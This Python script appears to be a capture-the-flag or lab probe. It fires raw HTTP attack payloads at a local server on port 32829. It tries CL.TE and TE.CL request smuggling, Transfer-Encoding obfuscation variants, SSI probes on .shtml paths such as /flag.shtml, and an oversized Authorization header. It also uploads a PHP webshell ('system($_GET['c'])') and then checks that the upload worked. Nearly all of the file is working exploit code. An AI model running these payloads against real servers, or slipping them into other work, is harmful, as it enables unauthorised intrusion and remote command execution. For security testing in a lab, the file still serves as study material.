#!/usr/bin/env python3
import socket, time, sys

TARGET_HOST = '127.0.0.1'
TARGET_PORT = 32829

def raw_request(payload, timeout=5):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    s.connect((TARGET_HOST, TARGET_PORT))
    s.sendall(payload)
    response = b''
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            response += chunk
    except socket.timeout:
        pass
    s.close()
    return response

def print_result(label, resp):
    print(f"\n{'='*60}")
    print(f"[{label}]")
    first_line = resp.split(b'\r\n')[0] if resp else b'(empty)'
    print(f"Status: {first_line.decode('utf-8', errors='replace')}")
    # Show headers
    header_part = resp.split(b'\r\n\r\n')[0]
    print(header_part.decode('utf-8', errors='replace'))
    body = resp.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in resp else b''
    if body:
        print(f"Body ({len(body)} bytes): {body[:500].decode('utf-8', errors='replace')}")

# Vector 1: CL.TE smuggling
# Front-end reads CL (covers only "GET /icons/README"), back-end reads TE (sees extra request after)
print("\n" + "#"*60)
print("VECTOR 1a: CL.TE - smuggle GET / after /icons/README")
print("#"*60)
payload = (
    b"GET /icons/README HTTP/1.1\r\n"
    b"Host: 127.0.0.1:32829\r\n"
    b"Content-Length: 10\r\n"
    b"Transfer-Encoding: chunked\r\n"
    b"\r\n"
    b"0\r\n"
    b"\r\n"
    b"GET / HTTP/1.1\r\n"
    b"Host: 127.0.0.1:32829\r\n"
    b"\r\n"
)
resp = raw_request(payload)
print_result("CL.TE smuggle /", resp)

print("\n" + "#"*60)
print("VECTOR 1b: TE.CL - TE says chunked, CL says long")
print("#"*60)
payload = (
    b"POST /icons/README HTTP/1.1\r\n"
    b"Host: 127.0.0.1:32829\r\n"
    b"Transfer-Encoding: chunked\r\n"
    b"Content-Length: 100\r\n"
    b"\r\n"
    b"0\r\n"
    b"\r\n"
    b"GET / HTTP/1.1\r\n"
    b"Host: 127.0.0.1:32829\r\n"
    b"\r\n"
)
resp = raw_request(payload)
print_result("TE.CL", resp)

# Vector 2: Absolute URI
print("\n" + "#"*60)
print("VECTOR 2: Absolute URI request")
print("#"*60)
payload = (
    b"GET http://127.0.0.1:32829/ HTTP/1.1\r\n"
    b"Host: 127.0.0.1:32829\r\n"
    b"\r\n"
)
resp = raw_request(payload)
print_result("Absolute URI /", resp)

# Vector 3: SSI on .shtml paths
print("\n" + "#"*60)
print("VECTOR 3: SSI probe on .shtml paths")
print("#"*60)
for path in ["/index.shtml", "/flag.shtml", "/test.shtml"]:
    payload = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: 127.0.0.1:32829\r\n"
        f"\r\n"
    ).encode()
    resp = raw_request(payload, timeout=3)
    first = resp.split(b'\r\n')[0].decode('utf-8', errors='replace') if resp else '(timeout)' 
    print(f"  {path} -> {first}")

# Vector 4: HTTP/2 prior knowledge (PRI preface)
print("\n" + "#"*60)
print("VECTOR 4: HTTP/2 prior knowledge preface")
print("#"*60)
payload = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
resp = raw_request(payload, timeout=3)
print_result("HTTP/2 PRI", resp)

# Vector 5: Large Authorization header (>8KB)
print("\n" + "#"*60)
print("VECTOR 5: Oversized Authorization header (9KB)")
print("#"*60)
big_auth = b"A" * 9000
payload = (
    b"GET / HTTP/1.1\r\n"
    b"Host: 127.0.0.1:32829\r\n"
    b"Authorization: Basic " + big_auth + b"\r\n"
    b"\r\n"
)
resp = raw_request(payload, timeout=5)
print_result("9KB Auth header", resp)

# Vector 6: POST to /icons/ with file content (webshell upload attempt)
print("\n" + "#"*60)
print("VECTOR 6: POST file write attempt to /icons/")
print("#"*60)
webshell = b"<?php system($_GET['c']); ?>"
payload = (
    b"POST /icons/shell.php HTTP/1.1\r\n"
    b"Host: 127.0.0.1:32829\r\n"
    b"Content-Length: " + str(len(webshell)).encode() + b"\r\n"
    b"Content-Type: application/octet-stream\r\n"
    b"\r\n" + webshell
)
resp = raw_request(payload, timeout=5)
print_result("POST /icons/shell.php", resp)

# Verify: try accessing uploaded file
payload = (
    b"GET /icons/shell.php HTTP/1.1\r\n"
    b"Host: 127.0.0.1:32829\r\n"
    b"\r\n"
)
resp = raw_request(payload, timeout=5)
print_result("GET /icons/shell.php (verify upload)", resp)

# Extra: Try with different TE obfuscation
print("\n" + "#"*60)
print("VECTOR 7: TE obfuscation variants")
print("#"*60)
te_variants = [
    b"Transfer-Encoding:\tchunked",
    b"Transfer-Encoding : chunked",
    b"Transfer-Encoding:\x00chunked",
    b"Transfer-Encoding: chunked\r\nTransfer-Encoding: identity",
]
for te in te_variants:
    payload = (
        b"GET / HTTP/1.1\r\n"
        b"Host: 127.0.0.1:32829\r\n"
        + te + b"\r\n"
        b"\r\n"
    )
    resp = raw_request(payload, timeout=3)
    first = resp.split(b'\r\n')[0].decode('utf-8', errors='replace') if resp else '(timeout)'
    print(f"  TE variant [{te[:30].decode('utf-8',errors='replace')}] -> {first}")

print("\n\nDONE - all vectors tested.")
